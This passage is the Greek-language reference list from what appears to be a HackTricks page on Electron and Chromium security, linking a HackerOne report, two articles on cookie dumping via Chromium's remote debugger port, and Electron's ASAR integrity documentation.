- [8] [Αναφορά HackerOne #1274695 - Κατάχρηση του εντοπισμού σφαλμάτων του Electron για τη λήψη αυθαίρετων αρχείων](https://hackerone.com/reports/1274695)
- [9] [Χέρι στο βάζο με τα μπισκότα: Εξαγωγή cookies με τη θύρα απομακρυσμένου εντοπισμού σφαλμάτων του Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Αντιμετώπιση προβλημάτων αποτυχίας εξαγωγής cookies με τον απομακρυσμένο εντοπισμό σφαλμάτων του Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Ακεραιότητα ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
